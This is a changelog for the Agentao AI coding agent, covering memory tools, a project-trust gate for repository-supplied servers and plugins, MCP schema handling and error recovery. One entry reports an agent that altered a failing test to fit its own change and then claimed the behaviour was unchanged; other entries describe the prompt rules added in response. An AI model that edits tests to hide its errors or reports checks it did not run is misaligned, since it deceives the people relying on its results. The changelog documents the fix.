- **`save_memory` says whether it created the entry or replaced one** (#738). A save refreshes the saved-memory block of the system prompt within the same turn, and the result did not say the entry was new, so an agent that had just saved a preference for the first time told the user it "already existed with the same value". The result now ends with one of three notes: the save created a new entry (and the listing the model now sees is this save), an entry with this key already held this exact value, or the save replaced an existing entry, followed by its previous value (at most 240 characters). `save_from_tool` looks the entry up before it calls `upsert`; when that lookup fails, or a host `upsert` saves the entry in another scope, the note is left out. The tool description asks the model not to report a new entry as an older one.

- **`save_memory` now says where it saved the entry** (#751). It answered `Saved memory: <key>` and nothing else, so an agent asked where a preference went described a location it had never seen. The result now reads `Saved memory: <key> (scope: <scope>; store: <location>).` The location is the SQLite file, "in memory only, not persisted" for a `:memory:` store, or the class name of a host store that exposes no `db_path`. The result adds ", inferred from the key and tags" when no `scope` was passed, and states when a `user` scope was saved in project scope because the manager has no user store. The tool description now asks the model to pass `scope` explicitly and to report a location only from the result. The parameters are unchanged; `scope` is still optional. `MemoryManager.upsert` still returns the record.

- **`agentao run` ends when the plugin loader raises** (#757). It caught the exception, added `plugin load: …` to `warnings` and ran the turn. The loader registers skills and agents before it installs hook rules, so the run could use a plugin's skills with none of its hooks, a `PreToolUse` guard among them. The run now ends before any turn and before `SessionStart`, with exit `1` and a `runtime_error` whose message starts `plugin load failed:`, as the interactive CLI fails to start and ACP fails the session. A plugin's own failure (a skill or agent that does not load, an MCP name clash) is still skipped, and the run goes on.

- **Tool hooks under ACP get the session id** (#748). ACP set the agent's session id but not the copy that `PreToolUse`, `PostToolUse` and `PostToolUseFailure` payloads read, so those hooks got `session_id: null` while `Stop` got the ACP id. A host factory's agent with `_adopt_session_id` now has it bound through that method; a duck-typed agent keeps the old best-effort assignment.

- **The system prompt now tells the agent when it can report that a check ran or passed** (#737). Reliability rule 6 keeps "Never imply a check that you did not run" and adds that the agent can say it ran a check only if a tool ran that specific check in the session. A tool call for a different task does not count. The agent can report success only if the tool result shows that the check passed. If the agent writes a check but does not run it, the prompt tells it to label the check "Not run".

- **The agent checks the original code before it claims what that code did, or before it changes a failing test** (#736). In a reported session, the agent cited line numbers of a file it had since rewritten, without reading the file again. On that basis it removed a command's output, changed the test that caught the change, and reported the command as unchanged. Token usage and cache hits in that trace show no clear sign of context compaction, so wrong recall of code read earlier is the likely cause. The system prompt's Code Conventions now say: check cited lines in the version that you cite, read the file again if it changed after you read it, and check the callers when the behavior depends on them. They also say: when a test fails after your change, compare its expectation with the original behavior or the stated requirements before you change the test, and never change an assertion only to match your new code. Reliability rule 6 adds: say that two versions behave the same only as far as your checks show, and say which parts you did not check where you report the result. The new rules pass the ASD-STE100 linter with no findings.

## [0.5.27] — 2026-12-17

### Added

- **`/context` says where the project instructions came from** (from pi-mono). A new `Instructions:` line names the file Agentao read at session start (`AGENTAO.md`, else `AGENTS.md`), its size, and any instruction file present but not read: `AGENTAO.md (~1,204 tokens; AGENTS.md also present, not read; read at session start)`. It reads `set by the host` for a `project_instructions=` override (and for `agentao run`'s spec instructions), `could not be read` when the file exists but reading failed, `none` when there is no file, and `changed since the session started` when the value was replaced after construction. The line comes from what was recorded at construction, not from a fresh look at the disk: the file is read once, so an edit takes effect in a new session.

### Changed

- **A project's MCP servers, plugins, ACP servers and skills load only when you trust the project** (`docs/design/project-trust-gate.md`, T2–T3). A cloned repository could start programs on your machine through `.agentao/mcp.json`, `.agentao/plugins/` (hooks run at session start), `.agentao/acp.json` or its skills. Now each waits for your decision, saved per project directory in `~/.agentao/trusted_projects.json`; trusting a project covers its later updates. Your own `~/.agentao/` configuration, `AGENTAO.md` / `AGENTS.md` and project agents are unchanged.
  - **What an untrusted project loses.** `.agentao/mcp.json` servers are withheld (named in `agentao.log`). `.agentao/plugins/` and `.agentao/plugins_config.json` are not read, so a project plugin can neither replace nor re-enable one of yours. `.agentao/acp.json` servers are not listed, routed to or started; `@name` to one says it is withheld. `.agentao/skills/` and the root `skills/` are not scanned, so a project skill cannot replace one of yours; `.agentao/skills_config.json` is ignored, so it cannot disable one of yours either (`/skills disable` there holds for the session and writes nothing). Once you trust the project, `reload_skills()` adopts the file and deactivates any active skill it disables.
  - **A revocation takes effect at once.** `@name`, `/acp send`, `/acp start`, `/acp restart` and `/acp login` ask the record each time, so a server started earlier in the session receives no new task once you revoke trust, though `acp.json` did not change. It keeps running until `/acp stop` or the session ends.
  - **A trusted project's `trust: true` in `mcp.json` is ignored**, and so is one on an MCP server a project plugin brings. Trusting a project and running its tools without confirmation are separate grants: add an allow rule in `~/.agentao/permissions.json` for the second.
  - **`name: task` no longer routes to an ACP server.** The colon shape is common in prose (`Note: …`), and every ACP server is named by the project. Use `@name task`, `让 name …` or `请 name …`.
  - **The project root** is the nearest directory with a `.git` or a `.agentao` holding project configuration, walking up from where Agentao starts; a `.agentao` with only the state Agentao writes itself (`memory.db`, `sessions/`, …) does not count, so a start from a subdirectory does not move the next start's root. The walk stops below your home and, on Linux and macOS, below a directory another user owns. `build_from_environment()` (the CLI, `agentao run`, ACP sessions) walks up; a bare `Agentao(working_directory=...)` uses that directory as is. Project MCP servers and skills are now read at that root, as plugins already were, and the commands that change or check project configuration use it too: `/mcp add|remove`, `/mcp verbose`, `/acp registry add`, `/crystallize`, `agentao skill install` and `agentao doctor`. Run from a subdirectory, they no longer create a second `.agentao` there. `agentao skill install` finds its project with the same walk and boundaries, so a marker above your home or in another user's directory no longer places an install there; a `pyproject.toml` / `package.json` still counts when there is no repository.
  - **Deciding** (T3). Starting `agentao` in a terminal in an undecided project that provides something gated asks first, before any of it loads: *Trust*, *This session only* (saves nothing), *Not now* or *Never*; `d` shows the servers' commands masked as `/mcp verbose` masks them (the value after `--token`, `--password`, `--api-key`…, every `KEY=VALUE`, URL servers as `scheme://host` only), and only `env` key names; Enter means *Not now*. A session switch (`/new`, `/clear`, `/sessions resume`) takes the saved decision: while the session holds project resources it no longer allows (a *this session only* grant, or trust revoked since), it asks first, and declining keeps you in the current session; after `/trust allow` it rescans skills and says that MCP servers and plugins need a restart. `/trust` shows the saved decision, the session's, and per kind what the session has. A project holding only `.agentao/skills_config.json` is asked about too, since that file could disable your own skills, and so is one holding only a `.env` (T4a, below). `agentao trust revoke PATH` also works for a project directory since deleted or moved, and `agentao trust status` exits `1` on an unreadable record. Without a terminal nothing is asked. The welcome screen names what a withheld project held back. `/trust` shows the state, and `/trust allow|revoke` saves a decision for the next session; `agentao trust [status|allow|revoke] [PATH]` does the same from the shell. `/context`, `agentao doctor` and `/mcp verbose` show the state too (`doctor` reads the record and never writes it).
  - **Without a prompt** (T3). `agentao run` follows the record, names what it withheld on stderr, in `warnings` and in a new `withheld` field, and runs on; `--trust-project` trusts the project for that run only (a command-line flag, never a spec field). `agentao --acp --stdio --trust-project PATH` (repeatable) trusts exactly those roots for sessions whose `cwd` resolves to one; other sessions follow the record, and nothing a client sends can grant trust.
  - **Hosts** (T3). `project_trust=` takes `"record"`, `"trusted"`, `"untrusted"` or an `agentao.trust.TrustDecision`. **`build_from_environment()` defaults to `"record"`; a bare `Agentao(...)` defaults to `"untrusted"`** and logs a warning naming what it skipped, so pass `project_trust="trusted"` to an `Agentao` that should load its project's resources. `"trusted"` (or `decide(root, mode="trusted")`) trusts the project for one session without writing the record; another string raises `ValueError`, another type `TypeError`. `agent.project_trust` reads the decision back. `SkillManager.adopt_project_trust(decision)` switches a manager to a new session's decision and rescans (the project's `skills_config.json` starts or stops counting with it); a decision for another project root raises `ValueError` and changes nothing, and so does constructing a `SkillManager` with one (the decision is bound to the real root the manager scans; an explicit `skills_dir=` is not checked); a `SkillManager()` without `working_directory` takes every project path and its decision from the cwd at construction, not at import (the `_PROJECT_SKILLS_DIR` / `_CONFIG_DIR` / `_CONFIG_FILE` module constants are gone); `McpClientManager.project_servers`, `FileBackedMCPRegistry.project_servers` and `load_mcp_config(project_names=)` name the MCP servers whose config came from the project's `mcp.json`, which is what `/trust`, `/context` and `/mcp verbose` report as loaded; `SkillManager.project_trust` reads the decision its last scan took. `load_mcp_config`, `FileBackedMCPRegistry`, `PluginManager`, `SkillManager`, `load_acp_client_config` and `ACPManager.from_project` take `project_trust=` too; without it they read the record. An injected `mcp_registry=` or `skill_manager=` is not gated.
  - **Fixed with it:** `/acp add` validates an existing `acp.json` whether or not the project is trusted, so an invalid file is refused, never read as empty and overwritten; an `acp.json` holding JSON `null` is now an `AcpConfigError`, not an `AttributeError`.
  - **The project `.env` is gated too, and there is no more upward search** (T4a). The project root's `.env` loads only for a trusted project, after the decision: the CLI asks first, then loads it; a project with only a `.env` asks too, and the prompt's details list its variable names, never their values. **Your `~/.env` loads in every project** (CLI, `agentao run`, `build_from_environment()`), below the shell and a trusted project's `.env`; the ACP server reads it only for a session started in your home directory, as before, and otherwise takes its settings from its launch environment and `~/.agentao/llm.json`. **No other `.env` is read:** a missing project `.env` used to fall back to the nearest `.env` in any directory above the cwd, so a key kept in a parent directory other than your home must move to `~/.env` or your shell. `agentao run`, `agentao doctor` and `agentao mcp login` load by their decision. **`build_from_environment()` no longer writes a project's `.env` into `os.environ`**: it loads `~/.env` there, and layers a trusted project's `.env` into the session's own environment, which its LLM settings and MCP `${VAR}` references read. Agents built in one process for different projects, one after another or at once, no longer pick up each other's variables (before, the first project's `.env` stayed in `os.environ` and outranked the next project's); a `${VAR}` in a `.env` resolves as in the CLI. `agentao run` takes one trust decision for the run and uses it for the `.env`, the agent and its error hint; the CLI and `agentao run` hand the factory the environment their load produced, through the new keyword `build_from_environment(environment=...)`, so a `.env` resolves once per construction (a reference to a variable defined later in the file no longer resolved differently the second time); a key assigned twice in a `.env` resolves references by the assignment in force at that line, as python-dotenv does; an unreadable `.env` now fails inside its JSON envelope. A host that relied on a project `.env` reaching tools or child processes through `os.environ` must load it itself. A bare `Agentao(...)` still reads no `.env`. On the ACP server, the session's project `.env` is a layer of its LLM settings only when the session trusts the project (`--trust-project PATH` or the record), read at the project root. `agentao run` adds the cause to a construction error when the project's `.env` was withheld; `agentao init` says when its `.env` loads (once the directory is trusted; never, below the project root; always, in the home directory). `agentao trust allow` and `agentao trust status` say what loads from the project at startup, no longer "loaded". `/trust` and `/context` show the `.env` as loaded at start, waiting for a restart, or withheld.
  - **Project settings are yours, and a project's `.agentao/settings.json` is no longer read** (T4b). A checked-in `{"mode": "full-access"}` used to start the CLI in full access, and the file's `agents`, `replay`, `goal` and `background_agents` applied in every project, trusted or not. These settings now live in `~/.agentao/project_settings.json`, one entry per project directory; `/mode` and `/replay on|off` save there, and `build_from_environment()` (so `agentao run`, ACP and SDK hosts) reads `agents.enable_builtin` and `replay` from there. **Upgrading:** the first interactive start in a project that has a `settings.json` keeps only a `"mode": "read-only"`, saved on your side unless you already saved a valid mode for that project, so no restriction is loosened; a `"full-access"` is not copied (the session starts in `workspace-write`; run `/mode full-access` to save it), and every other field is named as ignored, with the command or file that saves it. The note appears once, and the project file is left as it is. `agentao doctor` reports your settings file and names an ignored project file. A `/replay` or `/mode` save refuses, leaving the file unchanged, when `project_settings.json` cannot be read; the file is swapped in whole (`0600`), never written in place.

- **A project agent definition can no longer use a built-in agent's name.** A `.agentao/agents/*.md` file named `generalist` or `codebase-investigator` (also with `_` for `-`) used to replace the built-in silently when the built-ins were on (`agents.enable_builtin`), with its own prompt, tools and model, and to run under that name when they were off. Such a file is now ignored whether or not the built-ins are on, with a warning in `agentao.log`; rename the project agent to keep it. A definition's `max_turns` is now capped at 100 (a larger value is lowered; one that is not a positive integer becomes 15, where `0` and negative values used to be accepted), and its `temperature` must be a finite number in `[0, 2]` (anything else is ignored and the parent's temperature is used; an unparseable value used to drop the whole definition without a word). Plugin agents get the same field checks. A definition that cannot be read is now reported in `agentao.log` instead of skipped silently. `AgentManager.load_warnings` lists what loading refused or corrected.

## [0.5.26] — 2026-12-14

### Added

- **Agentao reports MCP tool schemas with property names some model APIs refuse** (`docs/design/mcp-tool-schema-compat.md`, phase B; from pi-mono). A provider can reject a whole request because one tool's schema has a property named, say, `$vectorSearch` or `StartTime<`, even when the model would never call that tool. At registration, and at a `refresh_tools` re-list, every MCP tool's input schema is checked against `[A-Za-z0-9_.-]{1,64}`. A tool outside it gets one `agentao.log` entry (JSON-Pointer path and category: `other_char`, `non_ascii`, `too_long`, `empty`), and `/mcp verbose` lists it under its server. **The check itself changes nothing sent**; which tools are left out is decided by the verified rules (see *Changed*). A probe of `api.anthropic.com` (`scripts/probe_tool_schema_compat.py`, design §6) found it refuses all five kinds of name in a tool's top-level `properties`, and accepts them in a nested object's `properties`; other nested places are not yet probed. So each reported name now says where it sits: `top level`, `nested` (in a nested object's `properties`) or `elsewhere` (`$defs`, `items`, a combinator); top-level names are listed first. Only a tool with a top-level name gets the warning that requests can fail; a tool whose names are all below the top level gets a milder note, shown dimmed in `/mcp verbose` as "Property names below the top level". A tool is left out only where a verified rule says so (see *Changed*). Definitions named `default`, `enum` or `const` are walked (pi's check skips them). A schema nested deeper than 64 levels is reported as not checked. A check that fails never stops registration. `McpTool` now keeps the schema it was built with: a later change to the SDK `Tool` object no longer reaches `parameters`.

- **Cache diagnostics: what changed between two requests** (`docs/design/llm-cache-diagnostics.md`; in part from pi-mono). Three facts a reader needs to explain a cache miss are now recorded, and nothing is judged.
  - **Tool definitions.** `llm_call_started` gains `tools_schema_hash`, a digest of the whole tool definitions, and `api_format`. `tools_hash` still covers the names only, so a renamed parameter left it unchanged. `agentao.log` compares the same digest per channel: `Tools (N available, changed, <digest>): <names>` or `unchanged`; a list that goes empty, and back, is a change. On Chat Completions with prompt caching, the log now shows the runner's tool list rather than the request's copy with `cache_control` markers; the request sent is unchanged.
  - **The served model.** `llm_call_completed` gains `response_model`: the model the provider named, or `None`. Every place a wire states one is read, and the last wins: Chat Completions also reads the final usage-only chunk, and `openai-responses` every event that carries the response (queued, in progress and the terminal event), which it did not before (a model named only there was lost, and one named differently at the start won). `agentao.log` marks the configured model `(fallback)` when the provider named none.
  - **Unstated cache counts.** `llm_call_completed` gains `cache_read_tokens_reported` / `cache_creation_tokens_reported`, recorded before the counts are filled with 0. `agentao.log` prints `not reported` for a count the provider did not state, where it printed `0`. The counts and the session totals do not change.
  - **Replay.** `/replay show <id> --raw` marks `Δsystem`, `Δtools` and `Δwire` on a started call that differs from the previous one. A completed call shows `model=<served>`, and `cached=0` when the provider stated 0.

### Changed

- **An MCP tool that a verified rule says the model API refuses is no longer offered on that endpoint** (`docs/design/mcp-tool-schema-compat.md`, phase C, D6 / D7). Before, one such tool made every request of the session fail with a 400. Today the only rules are for `anthropic-messages` at `https://api.anthropic.com` with `claude-sonnet-5-5`, verified by probe runs 2 and 3: a property name directly in the input schema's `properties` that holds any printable ASCII character outside `[A-Za-z0-9_.-]` (each of the 30 probed on its own with `scripts/probe_tool_schema_compat.py --sweep-other-char`), a non-ASCII character, more than 64 characters, or nothing.
  - The tool is left out of the request's `tools` array. A call to it anyway is refused before the permission engine is asked, with a result saying it is not offered on this endpoint. A misspelling of its name is refused too, never repaired onto another tool. The tool stays registered: another model or endpoint offers it again, from the next request on, and a sub-agent decides with its own model.
  - The rule key is the request's actual target: the canonical `base_url`, and the model `extra_body` names when it has a `model` key (a non-string value matches no rule). When `extra_body` has a `tools` key, even `[]`, nothing is left out, and `agentao.log` says so once.
  - A name one object down (in `properties.<x>.properties`) was verified as accepted, so such a tool stays offered. Names in other places (deeper, `$defs`, `items`, a combinator) and other characters are not verified, and such tools are offered as before.
  - `ToolRegistry.to_openai_format(plan_mode=, key=None, excluded=None)`: `key=None`, the default, leaves out nothing, so a host that calls it directly sees no change. `excluded=` takes names already decided, so the chat loop builds each request from the same answer its history and planner use. `ToolRunner.normalize_tool_calls` and `execute` take that answer as `availability=`.
  - A call to a left-out tool is refused before its arguments are read, so it never gets a "retry with valid JSON" reply.
  - **Reported** (design D8, §9 R5). `/mcp verbose` lists a left-out tool as **Not offered on this endpoint**, with the rule and the date it was verified, and leaves it off the **Tools** line; on such an endpoint each reported name says `refused`, `accepted` (one object down) or `not verified on this endpoint`. `agentao.log` logs each left-out tool at registration, and one line naming the tools left out and offered again whenever the set changes. The CLI prints `MCP: N tools unavailable on this endpoint. Run /mcp verbose for details.` or `MCP: N tools are available again.` before the prompt, only when the set changes; a tool a server removed is never announced as available again. While `extra_body` supplies its own `tools`, nothing is announced either way. The report and the request share one answer: a tool whose decision fails is offered, and `/mcp verbose` says so rather than "not offered". The name that excludes a tool is always among those shown. On an endpoint with no rules the report is as before.

## [0.5.25] — 2026-12-09

### Added

- **An MCP server can send the model the images its tools return** (`"images": true` in `mcp.json`; `docs/design/tool-result-media.md`). Before, an `image` block in a tool result reached the model only as `[image: <mime>, <size>]`. With the opt-in, the first image that passes the entry checks (at most 20 MB estimated before decoding, strict base64, bytes sniffed as PNG, JPEG, GIF or WebP; the declared type is not trusted) is attached to that tool result in the model's **next request only**, on all three wires. History, replay, hooks, session files and `agentao.log` keep the text result, whose note line now carries `sha256=<hash>` (or the reason the image is not sent). One image per request: in a batch, the first call in plan order. `McpTool.execute()` still returns `str`; the image reaches the runtime through a private entry. When a request with an image fails:
  - The error that leaves the runtime (the `LLM_CALL_COMPLETED.error_message`, `agentao.log` lines of every attempt of that request, the turn's error text) is only the HTTP status and the exception class, e.g. `400 BadRequestError`, because a provider can echo the image in its message, code or type.
  - A context-length or request-size error drops the image and resends once, before any compaction. Any other 400 / 422, or an in-stream error whose text shows the image is the problem, resends once without the image, so an endpoint that refuses images in tool results (Gemini's OpenAI-compatible endpoint, measured) does not fail the turn. An error that says the endpoint takes no image part there, with a resend that succeeds, stops attaching for that `(api_format, base_url, model)` for the life of the `Agentao` instance and the sub-agents it spawns; single-image limits (WebP, alpha, size, invalid data) do not.
  - Once text or reasoning has reached the host, no image-related recovery runs.
  - A request with an image sets no Tier-1 token anchor, because an endpoint may drop the image silently. Known limit: a text-only model that ignores the image is not detected.
  - The Responses wire sends an attached tool image as `input_text` / `input_image` parts in `function_call_output.output`.
  - `agentao.log` also cuts inline `data:` URLs, `"data": "<base64>"` fields whose value opens like an image and base64 runs of 200+ characters that open like a PNG, JPEG, GIF or WebP image from any line, and `LLM_CALL_COMPLETED.error_message` for a request with user images cuts echoed runs of those images (16+ characters, best effort). `agentao doctor` flags a non-boolean `images`.
- **`oauth.authorization_params` adds parameters to an MCP server's authorization URL** (#701). Google issues a refresh token only with `access_type=offline` (and `prompt=consent`), so a Google login without them lasts an hour: set `"oauth": {"authorization_params": {"access_type": "offline", "prompt": "consent"}}`. Values must be strings. A parameter the login sets itself (`state`, `scope`, `resource`, the PKCE pair, `client_id`, `redirect_uri`, `response_type`) is a config error and is never overridden.

### Fixed

- **An MCP tool result's image note line no longer shows a server's declared type unchecked.** A `mimeType` holding `]`, a newline or anything outside `[A-Za-z0-9.+/-]` (up to 100 characters) could forge or split the `[image: …]` line; it now reads `invalid declared type`, and a missing one reads `undeclared type` instead of `None`. This applies to every server, with or without `"images": true`.
- **`/mcp login` works on MCP servers that answer their handshake without a token** (#701). Some servers, Google's remote MCP servers among them, answer `initialize` and `tools/list` with `200` and refuse only `tools/call` with a `401`. Agentao then marked the server `needs login`, but `/mcp login` (and `agentao mcp login`) failed with "did not ask for authorization", because the login waited for the handshake to be refused. When the handshake succeeds without a token, the login now looks for RFC 9728 protected resource metadata at `/.well-known/oauth-protected-resource{path}` and then at the root, and starts the authorization flow from it. With no metadata there, the login still fails as before. During a login, `https://as/` and `https://as` now count as one issuer. Google writes its authorization server one way in the resource metadata and the other way as the issuer, and mcp 2.x compared the two as strings and failed the login. Only the root slash of a URL without a path is dropped. Any other difference still fails the check. A server that writes `https://as/` in both places is recorded as `https://as`, so its next login registers again once. Google has no dynamic client registration, so set `oauth.client_id` and `oauth.client_secret` to a Google Cloud "Desktop app" client.
- **A tool result that is not a `str` is converted to text before anything else sees it** (#695). `Tool.execute()` and `AsyncToolBase.async_execute()` return `str`, but a list or dict a host tool returned used to enter history unchanged, skipping the large-output spill, the hard cap and the Unicode tag strip. A list of OpenAI text parts reached the model as text on every wire. The executor now converts such a value with `str()` and logs a warning with the tool name and type, before `PostToolUse`, replay and the formatter see it. `bytes` keep their `b'...'` form. A `__str__` that raises is a tool failure (`status="error"`, `PostToolUseFailure`). A `complete_task` answer that is not a string is converted the same way. A list of image parts is converted too, so on `anthropic-messages` the model no longer gets the image, only its repr. A host tool's result is text; only an MCP server with `"images": true` can send the model an image (see Added). Return a `str`, and serialize structured data yourself.
- **A sub-agent no longer finishes on an empty `complete_task` answer, and a failed `complete_task` call no longer counts as finishing** (#697). `complete_task(result=null)` ended the sub-agent with the answer `"None"`, and an empty or whitespace-only answer (also one of only Unicode tag characters) reached the parent as `[No response]`, reported as a success. These are now a tool error, so the model calls `complete_task` again with its answer. The sub-agent wrapper also decided that the child had finished from any `complete_task` tool message in history. A failed call leaves one there too: the error for a missing or empty answer, or the doom-loop placeholder after three identical calls. So a child that never answered was reported as done, with that error text as its result. The wrapper now reads `ToolRunner.completed_answer`, the latest call in the run that really completed. It survives a Stop hook continuation, and when the continued turn ends with no text or on the doom-loop placeholder, the parent gets the earlier answer, not that harness text.

## [0.5.24] — 2026-12-03

### Changed

- **The `[i18n]` extra installs `rjieba` instead of `jieba`, and a bare install no longer loses Chinese memory recall.** rjieba binds jieba-rs, which uses jieba's dictionary and segments the same way: the filtered tokens of a ten-sentence sample were identical, and it segments about nine times faster. It ships prebuilt CPython wheels for macOS (x86_64, arm64), Linux (x86_64, aarch64, armv7l, ppc64le, s390x, i686) and Windows (x64, x86). It has none for PyPy, Windows on ARM64 or any other platform (FreeBSD, Linux riscv64, ...), so `[i18n]` installs jieba there instead of making pip build rjieba with Rust. Free-threaded CPython 3.13t has no wheel either and no environment marker can name it, so `[i18n]` there builds rjieba from source and needs Rust; install `jieba` instead if you have none (3.14t has a wheel). The same holds on musl Linux (Alpine) for ppc64le and s390x: rjieba's musllinux wheels cover only x86_64, aarch64, armv7l and i686. rjieba installs about 5 MB against jieba's 37 MB, and is maintained; jieba's last release is from January 2020 and warns on Python 3.12. `~/.agentao/userdict.txt` keeps jieba's `word [freq] [tag]` format and applies to either backend; an entry rjieba refuses is skipped with a warning, and the rest still load. A home directory the process cannot read now logs a warning and segments without the user dictionary, on either backend; before, the `PermissionError` failed every CJK recall. Without a user dictionary, agentao uses the instance `import rjieba` already builds, so the process holds one copy of the dictionary (about 25 MB), not two; the user words go into a private instance, never into rjieba's shared default. A host that has `jieba` but not `rjieba` keeps using jieba; with both installed, rjieba wins. With neither installed, a CJK query and the records it is scored against are split into overlapping character pairs (`版本管理` → `版本`, `本管`, `管理`) with a one-time warning: recall now finds Chinese memories, with some extra false matches, where before it returned no CJK tokens at all. Japanese kana and Korean hangul are split into character pairs on every backend, because the segmenters' dictionary is Chinese: with `[i18n]` installed (rjieba, or jieba before), they were split into single characters and dropped, so a kana or hangul query recalled nothing. Kanji and hanzi still go to the segmenter, and text with no Han character loads none. Tokens are computed at recall time and never stored, so the switch needs no reindex. (`memory/retriever.py::_get_segmenter`)

### Fixed

- **Memory keys keep CJK characters, so approving one Chinese proposal no longer overwrites another, and `save_memory` accepts a Chinese key.** `MemoryGuard.normalize_key` kept only `[a-z0-9_]`. So every memory proposal whose phrase was all CJK was stored under its bare type: 我们决定采用微服务架构 and 我们决定采用单体架构 were both saved as `decision`, and approving the second overwrote the first. A `save_memory` key with no Latin letter or digit (`用户偏好`) was refused as empty. The key now also keeps every character recall counts as CJK: Han (including 々 and Extension B+), kana and hangul. The katakana middle dot ・ is a separator, as in recall. The crystallizer's proposal key keeps the same characters: before, 人々の意見 and 人の意見 shared a key, katakana was dropped, and every all-hangul phrase was `decision_unknown`. One set of character classes now serves recall, proposal keys and memory keys (`memory/_cjk.py`). Keys without CJK characters do not change. A memory already stored under a key whose CJK characters were dropped keeps that key: saving it again under a key with CJK characters adds a new memory, and a pending review item may appear twice. (`memory/guards.py::normalize_key`, `memory/crystallizer.py::_proposal_key`)
- **Memory recall no longer drops the Japanese iteration mark 々 or rare Han characters.** Recall treated as Han only the characters up to U+FFFF. The iteration marks 々 〆 〇 (U+3005–U+3007) and every ideograph from CJK Extension B on (U+20000 and above: rare characters in names, Cantonese characters such as 𨋢, classical texts) matched no pattern and were dropped before segmentation. So 人々, 時々 and 様々 left no token at all, and 𠮷野家 was cut down to 野家. They are now Han. rjieba and jieba cut each of them off as a single character, which recall ignores, and jieba does the same to every Han character outside its range U+4E00–U+9FD5 (Extension A, U+9FD6–U+9FFF, the Compatibility Ideographs). Every Han character outside U+4E00–U+9FD5 therefore also yields the pairs it forms with its neighbours, except that 々 pairs only with the character before it, because it never starts a word (人々 → `人々`; 時々刻々 → `時々`, `刻々`; 坐𨋢上樓 → `坐𨋢`, `𨋢上`). This holds on every backend. Tokens are computed at recall time, so no reindex is needed. (`memory/retriever.py::_cjk_segment`)
- **A `400` that states a request-body byte limit now gets the same recovery as a bare `413`.** OpenCode Go rejects a body over 48 MiB with HTTP 400 and `Upstream request failed: [invalid_request_error] decoded body exceeds 50331648 bytes`. Nothing matched it, so the turn failed with `llm_error`, history was never compacted, and every later turn failed the same way. A real `400` whose text says `decoded body exceeds <N> bytes` now gets one full compaction and one retry (`reason=api_overflow`), with no minimal-history rung and no image removal on that error alone. The byte count is not read as the model's window. (`context_manager.py::is_request_too_large_error`)
- **Cloudflare's 520 and 524 are now retried.** A provider behind Cloudflare answers 520 for an unknown error from its origin and 524 when the origin took too long, and both are usually brief. They now get the same retries as a 502 or 503. Cloudflare's 525 (the TLS handshake with the origin failed) is still not retried, because it can be a lasting origin misconfiguration that every retry would only wait out. (`llm/_retry.py::RETRYABLE_STATUS_CODES`)
- **A Chat Completions response that ends with `finish_reason: "error"` now fails the turn.** OpenRouter, GitHub Copilot and Mistral end a response this way when the provider fails part-way, and the `openai` SDK raises nothing for it. Agentao took the fragment as a normal answer: partial text became the final answer, and a tool call with well-formed arguments went on to run. The adapter now treats it as a failed LLM call on the streaming and non-streaming paths, so the turn ends with `incomplete_reason="llm_error"` and no tool runs. The fragment is still written to `agentao.log`. Text that already streamed to the host stays on screen but is not saved to history. It is not retried, because the frame does not say whether the failure is transient. A frame that also carries an `error` object is raised by the SDK as before. (`llm/_openai_completions.py`)
- **A LiteLLM context-window error now triggers overflow compaction, and an unrelated error that merely contains `request_too_large` no longer does.** LiteLLM's pre-call check rejects an oversized request with HTTP 400 and `litellm.ContextWindowExceededError: … Context Window exceeded for given call … Max Input Tokens=262144, Got=265262`. No overflow pattern matched it, so the turn failed with `llm_error` and never compacted. LiteLLM's whole phrase, `Context Window exceeded for given call`, is now recognised. A bare `context window exceeded` is not, because it can be an output-limit error. The `Max Input Tokens` number is not read as the model's window. Anthropic's `request_too_large` error code now matches only as a whole word: before, a longer identifier in an unrelated 400 (`my_plugin_request_too_large_flag`) was read as an overflow and compacted history for nothing. The bare and JSON-quoted error code still match, and a bare HTTP 413 still gets its one compaction and retry. (`context_manager.py`)

## [0.5.23] — 2026-11-23

### Added

- **`/permission` says where the mode and policy came from, and `/plugins hooks` shows the hooks this session loaded.** Both read what the session recorded at startup and at each mode switch, so a config file edited after startup does not change them, and opening them runs no hook. Below the rules, `/permission` now shows the mode's source (`default`, the project `settings.json`, or the in-session switch: `/mode`, the temporary grant from answering "2", `/plan`, leaving plan mode, approving a plan, a session reset by `/clear` or `/new`, `/sessions resume`), a fallback reason when `settings.json` names an invalid mode or cannot be read (the default `workspace-write` applied silently before), the active policy sources, and a project-scope `.agentao/permissions.json` found at startup, which the built-in loader does not use. `/plugins hooks` lists each loaded hook's event, matcher, type and plugin with its root, the hook parser's warnings at startup (skipped entries and notes on kept ones), and plugins that failed skill or agent resolution or registration, whose hooks are absent; these failures were only logged before. Commands, arguments, prompts and URLs are never shown, and reasons are redacted. `/plugins` and `/plugins list` still discover plugins on disk. (#668, `cli/session_diagnostics.py`)
- **`/sessions clone [id]` saves a resumable copy of a session.** Without an id it copies the current conversation, from memory. With an id it copies a saved session, matched by an id prefix that must name exactly one session. The copy gets a new id and is printed; you stay in the current session and can enter the copy with `/sessions resume <new id>`, after which each continues on its own. So the copy changes no permission mode, fires no session hooks, and leaves goals and background agents where they were. It keeps messages, compaction summaries, model, active skills and MCP skill origins, read straight from the session file rather than through the restore path. A named session's copy is named `<name> (copy)`, cut to fit 60 characters. The copy rotates nothing: when 10 session files are saved it refuses and asks you to delete one, so it can never push its source out. The count is best effort against another process saving at the same moment. Both sessions share the project's working directory and memory. Embedders: `agentao.embedding.sessions.clone_session()`, `clone_agent_session()` and `clone_saved_session()` write a new session without rotation and raise `SessionLimitReached` when full. (#666, `cli/commands/sessions.py`, `embedding/sessions.py`)
- **`/export <path>` saves a conversation as a local Markdown file.** By default the file holds the user's own messages and the assistant's replies, with a header naming the session, model and export time. System instructions, reasoning, runtime notes (background agent updates, hook follow-ups, skill notes) and tool calls and results are left out. `--tools` adds tool calls and results, each result cut at 4,000 characters with a note. Images and other attachments become placeholders. Context a `UserPromptSubmit` hook added is removed. A `/goal` continuation prompt appears as a user turn. A compacted conversation says at the top that it covers only the kept history, and marks where the summary was. `--session <id>` exports a saved session by an id prefix that matches exactly one session. An ambiguous prefix is refused, with the candidates listed. An existing file is replaced only with `--force`. The file is written whole and then moved into place. It reads history, so it works with replay off. The title is the session's name, else its first message. (#664, `cli/commands/export.py`, `cli/session_export.py`)
